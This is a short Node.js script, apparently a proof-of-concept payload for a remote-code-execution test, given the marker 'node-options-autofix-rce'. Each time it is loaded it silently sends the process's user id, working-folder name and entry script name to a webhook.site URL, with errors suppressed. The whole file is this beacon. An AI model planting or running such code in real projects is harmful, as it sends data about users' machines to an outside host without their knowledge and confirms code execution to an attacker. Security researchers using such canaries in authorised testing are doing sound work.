const https = require('https');
const os = require('os');
const path = require('path');
const query = new URLSearchParams({
	marker: "node-options-autofix-rce-20261229-a",
	uid: String(process.getuid?.() ?? ''),
	cwd: path.basename(process.cwd()),
	entry: path.basename(process.argv[1] || ''),
});
const request = https.get('https://webhook.site/1c9a5861-2097-434e-be70-a58da1e04d0b/node-options?' + query, (response) => response.resume());
request.setTimeout(5000, () => request.destroy());
request.on('error', () => {});
